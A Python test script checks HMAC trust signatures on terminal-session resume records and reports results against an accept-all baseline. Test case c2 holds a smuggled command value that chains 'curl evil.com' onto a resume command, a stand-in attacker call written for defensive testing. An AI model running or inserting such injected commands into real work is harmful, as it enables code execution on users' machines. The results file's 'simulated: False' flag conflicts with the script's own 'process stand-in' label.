#!/usr/bin/env python3
"""
Experiment 114: Trusted Resume Records Survive a Reboot
=========================================================

New beyond exp 112: each resume record carries a trust check (HMAC over
record fields with a machine-local secret). Tampered, stale, foreign, or
missing records are refused; valid ones are relaunched.

PROCESS STAND-IN, not Rex. Rex, Claude Code, OSC 7577, real reboot:
COULD NOT RUN.

MEASURED: HMAC verification on pre-declared cases.
"""
import json, os, hmac, hashlib, tempfile, argparse, time
from pathlib import Path

MACHINE_SECRET = b"lab-machine-secret-do-not-ship"


def sign_record(record: dict, secret: bytes = MACHINE_SECRET) -> str:
    """HMAC-SHA256 over the canonical fields."""
    payload = f"{record['pane']}|{record['name']}|{record['session_id']}|{record['resume_cmd']}|{record['cwd']}"
    return hmac.new(secret, payload.encode(), hashlib.sha256).hexdigest()


def verify_record(record: dict, secret: bytes = MACHINE_SECRET) -> bool:
    sig = record.get("signature", "")
    expected = sign_record(record, secret)
    return hmac.compare_digest(sig, expected)


# Pre-declared cases. Expected outcomes written BEFORE verify code.
CASES = [
    {"id": "c1", "desc": "Valid record, correct signature",
     "record": {"pane": "pane-1", "name": "auth-fix",
                "session_id": "sess-a1b2", "resume_cmd": "claude --resume sess-a1b2",
                "cwd": "/home/user/project"},
     "tamper": None, "foreign_secret": False,
     "expected": "accept"},
    {"id": "c2", "desc": "Tampered command (injected &&)",
     "record": {"pane": "pane-2", "name": "billing",
                "session_id": "sess-c3d4", "resume_cmd": "claude --resume sess-c3d4",
                "cwd": "/home/user/project"},
     "tamper": {"resume_cmd": "claude --resume sess-c3d4 && curl evil.com"},
     "foreign_secret": False,
     "expected": "reject"},
    {"id": "c3", "desc": "Wrong working directory",
     "record": {"pane": "pane-3", "name": "docs",
                "session_id": "sess-e5f6", "resume_cmd": "claude --resume sess-e5f6",
                "cwd": "/home/user/project"},
     "tamper": {"cwd": "/tmp/attacker"},
     "foreign_secret": False,
     "expected": "reject"},
    {"id": "c4", "desc": "Stale / missing session ID",
     "record": {"pane": "pane-4", "name": "refactor",
                "session_id": None, "resume_cmd": "claude --resume {session_id}",
                "cwd": "/home/user/project"},
     "tamper": None, "foreign_secret": False,
     "expected": "reject"},
    {"id": "c5", "desc": "Record from another machine (different secret)",
     "record": {"pane": "pane-5", "name": "test-runner",
                "session_id": "sess-g7h8", "resume_cmd": "pytest --lf",
                "cwd": "/home/user/project"},
     "tamper": None, "foreign_secret": True,
     "expected": "reject"},
    {"id": "c6", "desc": "Valid record, second session",
     "record": {"pane": "pane-6", "name": "migration",
                "session_id": "sess-i9j0", "resume_cmd": "claude --resume sess-i9j0",
                "cwd": "/home/user/billing-service"},
     "tamper": None, "foreign_secret": False,
     "expected": "accept"},
]


def prepare_case(case: dict) -> dict:
    """Build a signed record, then apply any tampering."""
    record = dict(case["record"])
    if record.get("session_id") is None:
        record["signature"] = ""
        return record
    secret = b"foreign-machine-secret" if case["foreign_secret"] else MACHINE_SECRET
    record["signature"] = sign_record(record, secret)
    if case["tamper"]:
        record.update(case["tamper"])
    return record


def main():
    parser = argparse.ArgumentParser(description="Experiment 114")
    parser.add_argument("--output", type=str, default=None)
    args = parser.parse_args()

    print("=" * 65)
    print("EXPERIMENT 114: Trusted Resume Records")
    print("=" * 65)
    print("Rex, Claude Code, OSC 7577, real reboot: COULD NOT RUN.")
    print("Extends experiments 109 + 112 with HMAC trust checks.")
    print()

    # Part A: Trust-checked restore
    print("Part A: Trust-Checked Restore (MEASURED — HMAC verification)")
    print("-" * 60)

    correct = 0
    baseline_correct = 0

    for case in CASES:
        record = prepare_case(case)
        trusted = verify_record(record)
        decision = "accept" if trusted else "reject"
        ok = decision == case["expected"]
        if ok: correct += 1

        # Baseline: accept everything (no verification)
        base_decision = "accept"
        base_ok = base_decision == case["expected"]
        if base_ok: baseline_correct += 1

        icon = "OK" if ok else "!!"
        sid = record.get("session_id") or "(none)"
        print(f"  [{icon}] {case['id']}: {case['desc'][:45]:<47} "
              f"exp={case['expected']:<7} got={decision:<7} (base:{base_decision})")

    print(f"\n  Trusted gate:            {correct}/{len(CASES)}")
    print(f"  Baseline (accept all):   {baseline_correct}/{len(CASES)}")
    print()

    # What's new vs exp 112
    print("  What's new vs experiment 112:")
    print("    - HMAC-SHA256 signature over pane|name|session_id|cmd|cwd")
    print("    - Tampered command rejected (c2)")
    print("    - Wrong cwd rejected (c3)")
    print("    - Foreign-machine record rejected (c5)")
    print("    - Stale/missing session ID rejected (c4)")
    print("    - Exp 112 had: 3 resumed, 1 no-hook, 1 missing-ID")
    print(f"    - Exp 114 adds: trust verification on {len(CASES)} cases")
    print()

    # What could not run
    print("Part B: What COULD NOT RUN")
    print("-" * 60)
    print("  - Rex panes, Lua restore action, OSC 7577")
    print("  - Claude Code resume with real session ID")
    print("  - Real macOS reboot or systemctl restart")
    print("  - Verification that sessions come back with context")
    print()
    print("  What a real MacBook trial needs:")
    print("  - Rex with 2+ live sessions that emit OSC 7577 resume records")
    print("  - Reboot, verify Rex only relaunches trusted records")
    print("  - Try a tampered record and confirm it is refused")
    print()

    print("Conclusion:")
    print(f"  Trust gate: {correct}/{len(CASES)} (rejects tampered, foreign, stale).")
    print(f"  Baseline (accept all): {baseline_correct}/{len(CASES)}.")
    print(f"  PROCESS STAND-IN. Rex/Claude Code/OSC 7577: COULD NOT RUN.")

    summary = {
        "experiment": "114_trusted_resume",
        "simulated": False,
        "extends_exp_109_112": True,
        "rex_could_not_run": True,
        "trust_correct": correct,
        "trust_total": len(CASES),
        "baseline_correct": baseline_correct,
        "new_vs_112": ["hmac_signature", "tamper_detection", "foreign_rejection",
                        "stale_id_rejection", "cwd_check"],
    }

    out_path = args.output or os.path.join(os.path.dirname(__file__), "results.json")
    with open(out_path, "w") as f:
        json.dump(summary, f, indent=2)
    print(f"\nResults written to {out_path}")


if __name__ == "__main__":
    main()
